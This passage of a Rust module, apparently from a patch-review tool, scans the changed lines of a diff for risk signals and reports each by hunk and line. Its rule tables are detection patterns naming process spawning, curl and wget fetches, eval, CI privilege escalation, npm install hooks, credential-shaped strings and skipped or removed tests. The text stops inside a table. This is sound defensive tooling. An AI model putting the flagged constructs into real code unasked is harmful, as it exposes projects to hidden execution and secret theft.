// DDF integration: code-evidence risk signals with hunk addresses (plan 2026-10-30, Feature A).
// Design/status: docs/PLAN_AGENT_EVIDENCE_AND_OBSERVABILITY.md#feature-a-code-evidence-risk-signals
// Module index: docs/ARCHITECTURE.md#crates-as-built-030
//! Code evidence: what the changed lines of a patch do, found in the patch alone and pointed at
//! by hunk address and line, so an agent can check each claim instead of trusting it.
//!
//! The rules that read one line live in one table, `RULES`: one signal, the side of the change it
//! reads, the view it reads (code with comments and strings blanked, or the raw line), where it
//! applies, and what it matches. The integrity signals of a Rust hunk (a panic path, a trivial
//! assertion, a stub, a skipped or a removed test) are read from the tokens of each side of the
//! hunk, across its lines (the module `rust_tokens`). Evidence is lexical ([`EVIDENCE_BASIS`]): it
//! finds tokens, it never proves a change is safe, and a construct built at run time, or one
//! the hunk shows only a part of, can hide from it.
//!
//! A section of a patch is a file here, and what is read together is first hunks of one
//! section. The parser of release 0.8.4 refuses a patch that names one path in more than one
//! section, except the orders Git applies one after the other: a change in place after a
//! section that wrote the path, and a new file after a deleted file. Plain `git apply` applies
//! the sections of such a patch to the same file, so in the reading of a patch they are also
//! one file ([`CarriedShares`]): a copy of the first with the hunks of all of them, read by
//! every reading, those that join hunks among them, within the patch's bound, and what it finds
//! is reported on the section that holds the line. Before 2026-11-18 a construct that one
//! section begins and the next ends was read in two halves, as two files, in every release
//! (seventh independent review, IR7-H-2). A section read as the only file of its patch
//! (`file_evidence`) is read alone.
//!
//! Every hunk is also read as release 0.8.4 reads it ([`HunkLabels`]): line by line, in the
//! reading of 0.8.3 and in the compiler's lexer's, and for a file the patch creates in several
//! hunks once more, carried from hunk to hunk within the patch's bound ([`CarriedShares`]), by
//! the rules of that release. What it finds is united with what the readings above find, so
//! no answer is lower than that release's.

use crate::lexical::{
    Carried, Language, Readings, RustStart, ScanState, carried_view, code_view, has_rust_token,
    has_token_where, is_boundary_blocker, is_ident, rust_legacy_views, rust_name_at, rust_shebang,
    rust_side, rust_white, scalar_reading, toml_strings,
};
use crate::rust_tokens;
use deep_diff_forge_core::{FileStatus, HunkId, PatchHunk, PatchLine, PatchLineKind, ReviewFile};
use std::cell::Cell;

/// The basis of the first rung: what every item carried before [`Basis`] existed, and what an
/// item found by a token on one line still carries.
pub const EVIDENCE_BASIS: &str = Basis::Lexical.label();

/// The most evidence items a file reports; the score still counts every signal found.
pub const MAX_EVIDENCE_PER_FILE: usize = 32;

/// The most text the reading carried from one hunk of a created file to the next reads in a
/// whole patch: bytes of the lines of the new side, each counted with its end. The created
/// files of a patch share it in patch order ([`CarriedShares`]): each is read together from
/// its first hunk up to the hunk that would take it past what the files before it left, and
/// each hunk from that one on alone.
const CARRIED_BYTES: usize = 256 * 1024;

/// The longest line, in bytes, the reading carried from hunk to hunk reads: the hunk that has
/// a longer line on its new side, and every hunk after it, is read alone. The cost of the
/// released JavaScript scanner grows as the square of a word's length, so this, with
/// [`CARRIED_BYTES`], is what bounds the time the carried reading takes.
const CARRIED_LINE_BYTES: usize = 512;

/// What a changed line does that a reviewer should see first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum EvidenceSignal {
    /// Rust `unsafe` added.
    UnsafeAdded,
    /// A process is started (`Command::new`, `subprocess`, `child_process`, `exec.Command`).
    ProcessSpawn,
    /// A network call or download (`reqwest`, `requests`, `fetch(`, `curl`, `wget`).
    NetworkFetch,
    /// Code built and run from data (`eval(`, `exec(`, `new Function(`, shell `eval`).
    DynamicEval,
    /// A CI workflow gains a privilege (`pull_request_target`, write permissions, inherited
    /// secrets).
    CiPrivilege,
    /// Code that runs at build or install time (`build.rs`, `setup.py`, npm install hooks).
    BuildHook,
    /// Text shaped like a credential (a private key header, a cloud or forge token).
    SecretLike,
    /// A lint, type or coverage check is switched off (`#[allow(`, `# noqa`, `@ts-ignore`).
    CheckSuppressed,
    /// A test is removed.
    TestRemoved,
    /// A test is switched off where it stands (`#[ignore]`, `pytest.mark.skip`, `it.skip(`,
    /// `t.Skip(`): it still reads as a test and checks nothing.
    TestSkipped,
    /// An assertion that cannot fail (`assert!(true)`, `assert True`, `expect(true).toBe(true)`).
    TrivialAssert,
    /// A placeholder where code should be (`todo!(`, `unimplemented!(`,
    /// `raise NotImplementedError`).
    StubAdded,
    /// An error is caught and dropped: an `except` whose body is `pass`, an empty `catch` block,
    /// an empty `if err != nil` block, `_ = err`, an `Err(_)` arm that does nothing.
    ErrorSwallowed,
    /// A call that panics on failure is added (Rust `unwrap` and `expect`, called as a method
    /// or by a path, or the standard one passed as a function). It is reported in test code
    /// too: nothing in a patch proves that code is test code, and an item the hunk shows under
    /// a test attribute says so ([`Evidence::test_likely`]).
    PanicPathAdded,
}

impl EvidenceSignal {
    /// Every signal, in the order scores and output list them.
    pub const ALL: [Self; 14] = [
        Self::UnsafeAdded,
        Self::ProcessSpawn,
        Self::NetworkFetch,
        Self::DynamicEval,
        Self::CiPrivilege,
        Self::BuildHook,
        Self::SecretLike,
        Self::CheckSuppressed,
        Self::TestRemoved,
        Self::TestSkipped,
        Self::TrivialAssert,
        Self::StubAdded,
        Self::ErrorSwallowed,
        Self::PanicPathAdded,
    ];

    /// Stable snake-case label for machine output.
    #[must_use]
    pub const fn label(self) -> &'static str {
        match self {
            Self::UnsafeAdded => "unsafe_added",
            Self::ProcessSpawn => "process_spawn",
            Self::NetworkFetch => "network_fetch",
            Self::DynamicEval => "dynamic_eval",
            Self::CiPrivilege => "ci_privilege",
            Self::BuildHook => "build_hook",
            Self::SecretLike => "secret_like",
            Self::CheckSuppressed => "check_suppressed",
            Self::TestRemoved => "test_removed",
            Self::TestSkipped => "test_skipped",
            Self::TrivialAssert => "trivial_assert",
            Self::StubAdded => "stub_added",
            Self::ErrorSwallowed => "error_swallowed",
            Self::PanicPathAdded => "panic_path_added",
        }
    }

    /// The score a file gains once for carrying this signal (the one weight table).
    #[must_use]
    pub const fn weight(self) -> u32 {
        match self {
            Self::SecretLike => 5,
            Self::UnsafeAdded | Self::ProcessSpawn | Self::DynamicEval | Self::CiPrivilege => 4,
            Self::NetworkFetch
            | Self::BuildHook
            | Self::TestRemoved
            | Self::TestSkipped
            | Self::TrivialAssert
            | Self::StubAdded
            | Self::ErrorSwallowed
            | Self::PanicPathAdded => 3,
            Self::CheckSuppressed => 2,
        }
    }

    /// Whether release 0.8.3 had this signal: the first nine of [`Self::ALL`], which is all
    /// of that release's list, in its order.
    #[must_use]
    pub const fn in_release_0_8_3(self) -> bool {
        matches!(
            self,
            Self::UnsafeAdded
                | Self::ProcessSpawn
                | Self::NetworkFetch
                | Self::DynamicEval
                | Self::CiPrivilege
                | Self::BuildHook
                | Self::SecretLike
                | Self::CheckSuppressed
                | Self::TestRemoved
        )
    }

    /// Whether the signal is about a test losing its force. Such a signal lives in test files, so
    /// a test path does not halve its weight as it does every other signal's.
    #[must_use]
    pub const fn weakens_a_test(self) -> bool {
        matches!(
            self,
            Self::TestRemoved | Self::TestSkipped | Self::TrivialAssert
        )
    }
}

/// Which side of the change a line is on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Side {
    /// An added line, numbered on the new side.
    New,
    /// A removed line, numbered on the old side.
    Old,
}

impl Side {
    /// Stable label for machine output.
    #[must_use]
    pub const fn label(self) -> &'static str {
        match self {
            Self::New => "new",
            Self::Old => "old",
        }
    }
}

/// How an evidence item was found: the rung of the evidence ladder that confirmed it. A higher
/// rung sees more than a lower one, and an item states the highest that found it.
///
/// There was a third value, `syntax_fragment`, for an item a parser confirmed, until
/// 2026-11-14: the parser is out of the evidence path (the module `rust_tokens` says why).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Basis {
    /// One changed line, comments and strings blanked, matched by token.
    Lexical,
    /// Tokens read across the lines of one side of the hunk: a changed line with its
    /// neighbours.
    Hunk,
}

impl Basis {
    /// Stable label for machine output.
    #[must_use]
    pub const fn label(self) -> &'static str {
        match self {
            Self::Lexical => "lexical",
            Self::Hunk => "hunk",
        }
    }
}

/// One piece of evidence: a signal at a line of a hunk.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Evidence {
    pub signal: EvidenceSignal,
    /// The rung that found it ([`Basis`]).
    pub basis: Basis,
    /// The hunk, by id (for anchors) and by address (for machines).
    pub hunk: HunkId,
    pub address: String,
    pub side: Side,
    /// The line number on `side`.
    pub line: u32,
    /// The hunk shows this panic path inside the braces of an item whose attribute spells a
    /// test (`#[test]`, a path ending in `::test`, `#[rstest]`, `#[cfg(test)]`). It is a hint
    /// for a reader and never proof: an import can bind those names to anything, a hunk can
    /// sit under an open comment, and the braces are only counted. So the item stands, the
    /// score does not change, and what a judge sees is the same; a reader may weigh the item
    /// by it. Only ever true on [`EvidenceSignal::PanicPathAdded`].
    ///
    /// Nothing withdraws a panic path. Until 2026-11-14 a parser withdrew one that it "proved"
    /// to be inside a top-level `#[cfg(test)]` item of a file the patch creates whole. Five
    /// rounds of review each found another text that the grammar and the compiler read
    /// differently, every one compiled and run to a panic in production code (second
    /// independent review, IR2-H-1 to IR2-H-4), and that class has no end. The cost is that a
    /// panic path in a test module is reported, with this mark.
    pub test_likely: bool,
    /// Release 0.8.3 reported this item: this signal on this line of this hunk. In a Rust
    /// file that is what the reading of that release finds (`released_hits`); in any other
    /// file it is a signal that release had ([`EvidenceSignal::in_release_0_8_3`]), found in
    /// the hunk read alone, which is how that release read every hunk, by rules that have
    /// not changed since. The bounded list of a file keeps these items first
    /// ([`crate::rank::RankedFile::evidence`]); the mark is not printed.
    pub released: bool,
    /// A reading of this version finds it, alone or with another; false when only a reading
    /// kept for the floor does (0.8.3's of a Rust hunk, the frozen 0.8.4 one). By reader, not
    /// by `released`: a diagnostic's `reading` (`floor_only` when false). Not printed.
    pub read_now: bool,
    /// On [`EvidenceSignal::PanicPathAdded`] only, since 0.11.0 (F2a): the forms of the panic
    /// paths on this line, the case of its diagnostic, whose repairs differ. Not printed.
    pub panic_forms: PanicForms,
}

/// The forms of the panic paths on one line ([`Evidence::panic_forms`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum PanicForms {
    /// Not a panic path, or one no reading says the form of.
    #[default]
    None,
    /// A call that panics on failure: `unwrap`, `expect`.
    Call,
    /// A macro that panics where it is reached: `panic!`, `unreachable!`.
    Macro,
    /// Both on one line.
    Both,
}

impl PanicForms {
    /// The forms the bits of the reader of tokens name (`BY_CALL`, `BY_MACRO`).
    const fn of(bits: u8) -> Self {
        match (
            bits & rust_tokens::BY_CALL != 0,
            bits & rust_tokens::BY_MACRO != 0,
        ) {
            (true, true) => Self::Both,
            (true, false) => Self::Call,
            (false, true) => Self::Macro,
            (false, false) => Self::None,
        }
    }

    /// A call is among them.
    #[must_use]
    pub const fn call(self) -> bool {
        matches!(self, Self::Call | Self::Both)
    }

    /// A macro is among them.
    #[must_use]
    pub const fn by_macro(self) -> bool {
        matches!(self, Self::Macro | Self::Both)
    }
}

/// One finding of a hunk's scan: the side, the signal, the line, and whether the reading every
/// release up to 0.8.3 had finds it, alone or as well as another reading (a released finding;
/// `false`: only a further reading finds it). The mark travels beside the public [`Evidence`],
/// which keeps the shape it was released with ([`file_evidence_marked`]).
type Item = (Side, EvidenceSignal, u32, bool);

/// What part of a line a rule reads.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum View {
    /// Comments and string contents blanked.
    Code,
    /// The line as written (a suppression lives in a comment, a secret in a string).
    Raw,
}

/// Where a rule applies.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Scope {
    /// Files of these languages.
    Languages(&'static [Language]),
    /// Any file, any language or none.
    Any,
    /// CI workflow definitions (`.github/workflows/*.yml`, `.gitlab-ci.yml`).
    CiWorkflow,
    /// Build and install scripts (`build.rs`, `setup.py`).
    BuildScript,
    /// `package.json`.
    PackageJson,
    /// Cargo's manifest (`Cargo.toml`) and its configuration (`.cargo/config.toml`,
    /// `.cargo/config`), read as TOML ([`toml_strings`]).
    CargoFile,
    /// Cargo's manifest (`Cargo.toml`).
    CargoManifest,
}

/// What a rule looks for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Match {
    /// Any of these tokens. A trailing `*` makes a token a prefix (no boundary after it); a
    /// trailing `$` makes it end its statement: after it, only white space, then the end of the
    /// line, `,`, `;` or a comment.
    Tokens(&'static [&'static str]),
    /// Any line with code on it.
    AnyCode,
    /// A credential-shaped string ([`looks_like_secret`]).
    Secret,
    /// A JS import of one of these modules ([`imports_module`]).
    Imports(&'static [&'static str]),
    /// An error handler with nothing in it ([`empty_handler`]). It reads the line and the next
    /// line on the same side of the hunk, so what it finds has [`Basis::Hunk`].
    EmptyHandler,
    /// A lint switched off in a Cargo file ([`lint_off`]).
    LintOff,
    /// A build script or a procedural macro declared in Cargo's manifest ([`builds`]).
    Builds,
    /// One of `heads` (a whole word, with no [`is_boundary_blocker`] before it) followed by one
    /// of `tails`, with any whitespace before the tail and between its bytes: `# [allow(` is
    /// `#` and `[allow(`.
    Spaced {
        heads: &'static [&'static str],
        tails: &'static [&'static str],
    },
}

impl Match {
    /// The rung a match of this kind stands on.
    const fn basis(self) -> Basis {
        match self {
            Self::EmptyHandler => Basis::Hunk,
            Self::Tokens(_)
            | Self::AnyCode
            | Self::Secret
            | Self::Imports(_)
            | Self::LintOff
            | Self::Builds
            | Self::Spaced { .. } => Basis::Lexical,
        }
    }
}

#[derive(Debug, Clone, Copy)]
struct Rule {
    signal: EvidenceSignal,
    side: Side,
    view: View,
    scope: Scope,
    matches: Match,
}

const RUST: &[Language] = &[Language::Rust];
const PYTHON: &[Language] = &[Language::Python];
const JS: &[Language] = &[Language::JavaScript];
const GO: &[Language] = &[Language::Go];
const SHELL: &[Language] = &[Language::Shell];
const SHELL_OR_YAML: &[Language] = &[Language::Shell, Language::Yaml];

const fn rule(
    signal: EvidenceSignal,
    side: Side,
    view: View,
    scope: Scope,
    matches: Match,
) -> Rule {
    Rule {
        signal,
        side,
        view,
        scope,
        matches,
    }
}

use EvidenceSignal as S;

/// Every evidence rule that reads one line. A test builds one positive case per token from this
/// table, so a token cannot be added without a case that finds it. The Rust rules for a removed
/// or skipped test, a trivial assertion, a stub and a panic path are not here: they read the
/// tokens of a hunk across its lines (the module `rust_tokens`).
const RULES: &[Rule] = &[
    rule(
        S::UnsafeAdded,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["unsafe"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["Command::new", "process::Command"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "subprocess.",
            "os.system(",
            "os.popen(",
            "os.exec*",
            "os.spawn*",
            "pty.spawn(",
        ]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["child_process", "execSync(", "spawnSync(", "execFileSync("]),
    ),
    // The module is always named in a string, which the code view blanks, so the specifier is
    // read from the raw line wherever the code view shows an import.
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Imports(&["child_process"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["exec.Command(", "exec.CommandContext(", "syscall.Exec("]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&[
            "reqwest::",
            "ureq::",
            "TcpStream::connect",
            "UdpSocket::bind",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "requests.",
            "urllib.request",
            "http.client",
            "socket.socket(",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&[
            "fetch(",
            "XMLHttpRequest",
            "http.request(",
            "https.request(",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["http.Get(", "http.Post(", "http.NewRequest(", "net.Dial("]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(SHELL_OR_YAML),
        Match::Tokens(&["curl", "wget"]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&["eval(", "exec(", "compile(", "__import__("]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["eval(", "new Function("]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(SHELL),
        Match::Tokens(&["eval"]),
    ),
    rule(
        S::CiPrivilege,
        Side::New,
        View::Code,
        Scope::CiWorkflow,
        Match::Tokens(&[
            "pull_request_target",
            "write-all",
            "contents: write",
            "id-token: write",
            "packages: write",
            "actions: write",
            "secrets: inherit",
        ]),
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Code,
        Scope::BuildScript,
        Match::AnyCode,
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Raw,
        Scope::CargoManifest,
        Match::Builds,
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Raw,
        Scope::PackageJson,
        Match::Tokens(&[
            "\"preinstall\"",
            "\"install\"",
            "\"postinstall\"",
            "\"prepare\"",
        ]),
    ),
    rule(
        S::SecretLike,
        Side::New,
        View::Raw,
        Scope::Any,
        Match::Secret,
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        // the code: `#[allow(` in a comment or a string switches nothing off ([`floor_view`])
        View::Code,
        Scope::Languages(RUST),
        // whatever the spacing: `# [allow(` and `#! [allow(` are the same attributes; `expect`
        // switches the lint off as `allow` does
        Match::Spaced {
            heads: &["#"],
            tails: &["[allow(", "![allow(", "[expect(", "![expect("],
        },
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "# noqa",
            "#noqa",
            "# type: ignore",
            "# nosec",
            "# pragma: no cover",
        ]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(JS),
        Match::Tokens(&[
            "eslint-disable",
            "@ts-ignore",
            "@ts-nocheck",
            "@ts-expect-error",
        ]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(GO),
        Match::Tokens(&["//nolint", "// nolint", "#nosec"]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::CargoFile,
        Match::LintOff,
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&["def test*", "async def test*"]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["it(", "test(", "describe("]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["func Test*"]),
    ),
    // A decorator is code, so a skip named in a comment or a string is not one.
    rule(
        S::TestSkipped,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "pytest.mark.skip*",
            "pytest.mark.xfail",
            "pytest.skip(",
            "unittest.skip*",
            "self.skipTest(",
        ]),
    ),
    rule(
        S::TestSkipped,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&[
            "it.skip(",
            "test.skip(",
            "describe.skip(",
            "it.skipIf(",
            "test.skipIf(",
            "describe.skipIf(",
            "it.todo(",
            "test.todo(",
            "xit(",
            "xtest(",
            "xdescribe(",
        ]),
    ),
    rule(
        S::TestSkipped,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["t.Skip(", "t.Skipf(", "t.SkipNow("]),
    ),
    rule(
        S::TrivialAssert,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        // `assert True` only where the statement ends: `assert True == False` fails on every
        // run, and before 2026-11-22 the token was labelled whatever followed it (S3.16).
        Match::Tokens(&["assert True$", "self.assertTrue(True)"]),
    ),
    rule(
        S::TrivialAssert,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&[
            "expect(true).toBe(true)",
            "expect(true).toEqual(true)",
            "assert(true)",
            "assert.ok(true)",
        ]),
    ),
    // A placeholder named in a message string is blanked with the string, so only the forms
    // that are code are read: JS and Go have none.
    rule(
        S::StubAdded,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&["raise NotImplementedError"]),
    ),
    // An arm that names no error and does nothing is on one line: a token finds it.
    rule(
        S::ErrorSwallowed,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["Err(_) => {}", "Err(_) => ()"]),
    ),
    rule(
        S::ErrorSwallowed,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["_ = err"]),
    ),
    // A handler and its empty body are often two lines: these read the next line too.
    rule(
        S::ErrorSwallowed,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::EmptyHandler,
    ),
    rule(
        S::ErrorSwallowed,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::EmptyHandler,
    ),
    rule(
        S::ErrorSwallowed,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::EmptyHandler,
    ),
];

/// The rules release 0.8.3 had for a Rust file: the entries of `RULES` at commit `d4dbc91` (the
/// signed tag `v0.8.3`) that a Rust file can admit, in their order, as they were. They read the
/// view of that release ([`legacy_hits`]) and no other view, with the listed floor exceptions
/// ([`floor_view`]).
const LEGACY_RUST_RULES: &[Rule] = &[
    rule(
        S::UnsafeAdded,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["unsafe"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["Command::new", "process::Command"]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&[
            "reqwest::",
            "ureq::",
            "TcpStream::connect",
            "UdpSocket::bind",
        ]),
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Code,
        Scope::BuildScript,
        Match::AnyCode,
    ),
    rule(
        S::SecretLike,
        Side::New,
        View::Raw,
        Scope::Any,
        Match::Secret,
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(RUST),
        Match::Tokens(&["#[allow(", "#![allow("]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["#[test]", "#[tokio::test]", "#[rstest]"]),
    ),
];

/// The rules of releases 0.8.3 and 0.8.4 as they were: the table `RULES` of commit `d4dbc91`
/// (the signed tag `v0.8.3`), which release 0.8.4 (`0a27bc2`) kept unchanged, in its order.
/// The reading of release 0.8.4 ([`HunkLabels`]) asks these and no others, so that it finds
/// what that release finds, but for the listed floor exceptions ([`floor_view`]);
/// [`LEGACY_RUST_RULES`] are the ones of them a Rust file can admit.
const RELEASED_RULES: &[Rule] = &[
    rule(
        S::UnsafeAdded,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["unsafe"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["Command::new", "process::Command"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "subprocess.",
            "os.system(",
            "os.popen(",
            "os.exec*",
            "os.spawn*",
            "pty.spawn(",
        ]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["child_process", "execSync(", "spawnSync(", "execFileSync("]),
    ),
    // The module is always named in a string, which the code view blanks, so the specifier is
    // read from the raw line wherever the code view shows an import.
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Imports(&["child_process"]),
    ),
    rule(
        S::ProcessSpawn,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["exec.Command(", "exec.CommandContext(", "syscall.Exec("]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&[
            "reqwest::",
            "ureq::",
            "TcpStream::connect",
            "UdpSocket::bind",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "requests.",
            "urllib.request",
            "http.client",
            "socket.socket(",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&[
            "fetch(",
            "XMLHttpRequest",
            "http.request(",
            "https.request(",
        ]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["http.Get(", "http.Post(", "http.NewRequest(", "net.Dial("]),
    ),
    rule(
        S::NetworkFetch,
        Side::New,
        View::Code,
        Scope::Languages(SHELL_OR_YAML),
        Match::Tokens(&["curl", "wget"]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&["eval(", "exec(", "compile(", "__import__("]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["eval(", "new Function("]),
    ),
    rule(
        S::DynamicEval,
        Side::New,
        View::Code,
        Scope::Languages(SHELL),
        Match::Tokens(&["eval"]),
    ),
    rule(
        S::CiPrivilege,
        Side::New,
        View::Code,
        Scope::CiWorkflow,
        Match::Tokens(&[
            "pull_request_target",
            "write-all",
            "contents: write",
            "id-token: write",
            "packages: write",
            "actions: write",
            "secrets: inherit",
        ]),
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Code,
        Scope::BuildScript,
        Match::AnyCode,
    ),
    rule(
        S::BuildHook,
        Side::New,
        View::Raw,
        Scope::PackageJson,
        Match::Tokens(&[
            "\"preinstall\"",
            "\"install\"",
            "\"postinstall\"",
            "\"prepare\"",
        ]),
    ),
    rule(
        S::SecretLike,
        Side::New,
        View::Raw,
        Scope::Any,
        Match::Secret,
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(RUST),
        Match::Tokens(&["#[allow(", "#![allow("]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(PYTHON),
        Match::Tokens(&[
            "# noqa",
            "#noqa",
            "# type: ignore",
            "# nosec",
            "# pragma: no cover",
        ]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(JS),
        Match::Tokens(&[
            "eslint-disable",
            "@ts-ignore",
            "@ts-nocheck",
            "@ts-expect-error",
        ]),
    ),
    rule(
        S::CheckSuppressed,
        Side::New,
        View::Raw,
        Scope::Languages(GO),
        Match::Tokens(&["//nolint", "// nolint", "#nosec"]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(RUST),
        Match::Tokens(&["#[test]", "#[tokio::test]", "#[rstest]"]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(PYTHON),
        Match::Tokens(&["def test*", "async def test*"]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(JS),
        Match::Tokens(&["it(", "test(", "describe("]),
    ),
    rule(
        S::TestRemoved,
        Side::Old,
        View::Code,
        Scope::Languages(GO),
        Match::Tokens(&["func Test*"]),
    ),
];

/// The tokens of the Python rules of [`RULES`] that read code, each with its name parts in
/// braces (KI-394, lane UNI-4): the second reading ([`crate::spelled`]) may find a name part in
/// another spelling Python reads as that name (`ｅval(`, `raise ＮotImplementedError`), and every
/// other byte (a keyword, `True`, punctuation) as written, since Python refuses a keyword so
/// spelled (`ｒaise`, `ｄef`, `ａssert`, `Ｔrue`: Python 3.15.2). One entry for each token; a test
/// fails when a rule gains a token this table does not mark, and holds each brace to the
/// language's keywords (`every_python_and_js_token_has_its_name_parts_marked`).
const SPELLED_PYTHON: &[&str] = &[
    "{subprocess}.",
    "{os}.{system}(",
    "{os}.{popen}(",
    "{os}.{exec}*",
    "{os}.{spawn}*",
    "{pty}.{spawn}(",
    "{requests}.",
    "{urllib}.{request}",
    "{http}.{client}",
    "{socket}.{socket}(",
    "{eval}(",
    "{exec}(",
    "{compile}(",
    "{__import__}(",
    "def {test}*",
    "async def {test}*",
    "{pytest}.{mark}.{skip}*",
    "{pytest}.{mark}.{xfail}",
    "{pytest}.{skip}(",
    "{unittest}.{skip}*",
    "{self}.{skipTest}(",
    "assert True$",
    "{self}.{assertTrue}(True)",
    "raise {NotImplementedError}",
];

/// [`SPELLED_PYTHON`] for the JavaScript and TypeScript rules: a name part may be written with
/// escapes (`\u0065val(`, `new \u0046unction(`), a keyword not (`\u006eew`, `true` in
/// `expect(true)`: node v24.22.1 refuses an escaped keyword).
const SPELLED_JS: &[&str] = &[
    "{child_process}",
    "{execSync}(",
    "{spawnSync}(",
    "{execFileSync}(",
    "{fetch}(",
    "{XMLHttpRequest}",
    "{http}.{request}(",
    "{https}.{request}(",
    "{eval}(",
    "new {Function}(",
    "{it}(",
    "{test}(",
    "{describe}(",
    "{it}.{skip}(",
    "{test}.{skip}(",
    "{describe}.{skip}(",
    "{it}.{skipIf}(",
    "{test}.{skipIf}(",
    "{describe}.{skipIf}(",
